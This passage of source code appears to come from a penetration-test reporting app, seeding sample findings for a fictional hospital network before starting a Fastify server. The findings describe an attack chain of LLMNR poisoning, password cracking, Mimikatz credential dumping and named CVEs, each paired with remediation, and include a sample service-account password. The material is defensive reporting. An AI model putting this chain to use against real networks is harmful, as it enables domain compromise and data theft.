            cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N',
            order: 1,
            content: {
              description: '<p>Multiple servers in the Server VLAN are running outdated operating systems and software with known critical vulnerabilities for which public exploits are available.</p>',
              details: '<p>Network scanning identified the following unpatched systems:</p><ul><li><code>10.20.0.15</code> — Windows Server 2012 R2 (end of life October 2023), missing 47 critical patches</li><li><code>10.20.0.22</code> — Apache Tomcat 8.5.41 with CVE-2020-1938 (Ghostcat) — allows file read/inclusion via AJP connector</li><li><code>10.20.0.31</code> — OpenSSH 7.4 with multiple known vulnerabilities including CVE-2018-15473 (username enumeration)</li></ul><p>The Windows Server 2012 R2 host was particularly impactful as it hosted an internal scheduling application with connections to the EHR system.</p>',
              impact: '<ul><li>Known exploits allow remote code execution on unpatched servers</li><li>Compromised servers provide persistent access within the trusted server network</li><li>The Windows 2012 R2 system\'s EHR connectivity creates a path to ePHI exposure</li><li>End-of-life systems receive no further security patches</li></ul>',
              remediation: '<ul><li>Upgrade Windows Server 2012 R2 to a supported version (2022 or later) as a priority</li><li>Update Apache Tomcat and OpenSSH to current stable versions</li><li>Establish a vulnerability management program with SLAs: critical within 72 hours, high within 2 weeks</li><li>Isolate legacy systems that cannot be immediately upgraded behind additional firewall rules</li></ul>',
            },
          },
          {
            title: 'Shared Service Account with Excessive Privileges',
            severity: 'high',
            cvssScore: '7.8',
            cvssVector: 'CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H',
            order: 2,
            content: {
              description: '<p>The <code>svc_backup</code> domain service account has local administrator privileges on multiple servers and its password does not comply with the organization\'s password policy. This account was used as a pivot point to achieve domain compromise.</p>',
              details: '<p>After cracking the <code>svc_backup</code> password (captured via LLMNR poisoning), the account was found to have:</p><ul><li>Local administrator rights on 3 servers: <code>10.20.0.15</code>, <code>10.20.0.22</code>, <code>10.20.0.31</code></li><li>Password last changed 18 months ago</li><li>Password (<code>Backup2024!</code>) did not meet complexity requirements for service accounts</li><li>No interactive logon restrictions configured</li></ul><p>Using the local admin access, memory credentials were dumped from <code>10.20.0.15</code> using Mimikatz, recovering a Domain Admin NTLM hash that was cached from a recent administrative session.</p>',
              impact: '<ul><li>Single compromised service account enabled full domain compromise</li><li>Cached Domain Admin credentials on the server provided the final escalation step</li><li>The flat privilege model means any service account compromise has cascading impact</li></ul>',
              remediation: '<ul><li>Implement the principle of least privilege — restrict service accounts to only the resources they require</li><li>Deploy Group Managed Service Accounts (gMSA) for automatic password rotation</li><li>Enable the "Deny log on locally" and "Deny log on through Remote Desktop" policies for service accounts</li><li>Implement LAPS to ensure unique local admin passwords on every server</li><li>Configure Credential Guard on servers to protect cached credentials in memory</li></ul>',
            },
          },
          {
            title: 'Insufficient Network Segmentation',
            severity: 'low',
            cvssScore: '3.5',
            cvssVector: 'CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N',
            order: 3,
            content: {
              description: '<p>The corporate network uses a flat architecture with minimal segmentation between network zones, allowing unrestricted lateral movement between workstations, servers, and medical device segments.</p>',
              details: '<p>From a standard workstation on the corporate LAN (<code>10.10.0.0/16</code>), it was possible to reach all ports on systems in the Server VLAN (<code>10.20.0.0/24</code>) and the Medical Devices VLAN (<code>10.30.0.0/24</code>). No firewall rules, ACLs, or micro-segmentation policies restrict east-west traffic between these zones.</p><p>This lack of segmentation allowed the attack chain to progress from the corporate LAN to the server infrastructure without encountering any network-level barriers.</p>',
              impact: '<ul><li>Any compromised workstation has direct network access to critical servers and medical devices</li><li>Lateral movement is trivial with no network chokepoints for detection</li><li>Malware or ransomware can propagate freely across all network segments</li><li>Non-compliance with HIPAA technical safeguard requirements for network segmentation</li></ul>',
              remediation: '<ul><li>Implement VLAN segmentation with firewall rules restricting cross-zone traffic to only required ports and protocols</li><li>Deploy host-based firewalls on servers to limit inbound connections</li><li>Isolate the Medical Devices VLAN with strict ingress/egress rules allowing only necessary clinical data flows</li><li>Implement 802.1X port-based network access control to prevent rogue devices</li><li>Deploy network detection and response (NDR) tools to monitor east-west traffic</li></ul>',
            },
          },
        ],
      },
    ]

    for (const reportData of reports) {
      const { sections, findings, ...reportFields } = reportData
      const report = await prisma.report.create({
        data: {
          ...reportFields,
          createdBy: user.id,
          assignees: { connect: { id: user.id } },
          ...(defaultTemplateId ? { templateId: defaultTemplateId } : {}),
        },
      })

      if (sections.length > 0) {
        await prisma.section.createMany({
          data: sections.map(s => ({ reportId: report.id, title: s.title, content: s.content, order: s.order })),
        })
      }

      if (findings.length > 0) {
        await prisma.finding.createMany({
          data: findings.map(f => ({
            reportId: report.id,
            title: f.title,
            severity: f.severity,
            cvssScore: f.cvssScore,
            cvssVector: f.cvssVector,
            order: f.order,
            content: JSON.stringify(f.content),
          })),
        })
      }
    }

    fastify.log.info(`Seeded ${reports.length} demo reports for user ${user.id}`)
  }
}

// Backfill: ensure all users have default findingFields in settings
const backfillSettings = async () => {
  const users = await prisma.user.findMany({ select: { id: true, settings: true } })
  for (const user of users) {
    let settings = {}
    try { settings = JSON.parse(user.settings) } catch {}
    let needsUpdate = false
    if (!settings.findingFields) {
      settings.findingFields = DEFAULT_FINDING_FIELDS
      needsUpdate = true
    }
    if (!settings.defaultSections) {
      settings.defaultSections = DEFAULT_SECTIONS
      needsUpdate = true
    }
    if (!settings.defaultMetadataFields) {
      settings.defaultMetadataFields = DEFAULT_METADATA_FIELDS
      needsUpdate = true
    }
    if (!settings.reportStatuses) {
      settings.reportStatuses = DEFAULT_REPORT_STATUSES
      needsUpdate = true
    }
    if (!settings.severityColors) {
      settings.severityColors = DEFAULT_SEVERITY_COLORS
      needsUpdate = true
    }
    if (needsUpdate) {
      await prisma.user.update({
        where: { id: user.id },
        data: { settings: JSON.stringify(settings) }
      })
    }
  }
}

// Backfill: ensure all reports have at least the creator as an assignee
const backfillReportAssignments = async () => {
  const reports = await prisma.report.findMany({
    select: { id: true, createdBy: true, assignees: { select: { id: true } } }
  })
  for (const report of reports) {
    if (report.assignees.length === 0) {
      await prisma.report.update({
        where: { id: report.id },
        data: { assignees: { connect: { id: report.createdBy } } }
      })
    }
  }
}

// Start server
const start = async () => {
  try {
    await setupDefaultAdmin()
    await backfillSettings()
    await seedFindingTemplates()
    // seedDemoReports() (3 elaborate sample reports) is intentionally disabled:
    // the single matched demo report is seeded by seedDemoTemplateForUser, so a
    // fresh install ships exactly one template and one project.
    // await seedDemoReports()
    await backfillReportAssignments()

    const port = parseInt(process.env.PORT || '4000')
    const host = process.env.HOST || '0.0.0.0'

    await fastify.listen({ port, host })
    fastify.log.info(`Server running at http://${host}:${port}`)
  } catch (err) {
    fastify.log.error(err)
    process.exit(1)
  }
}

start()
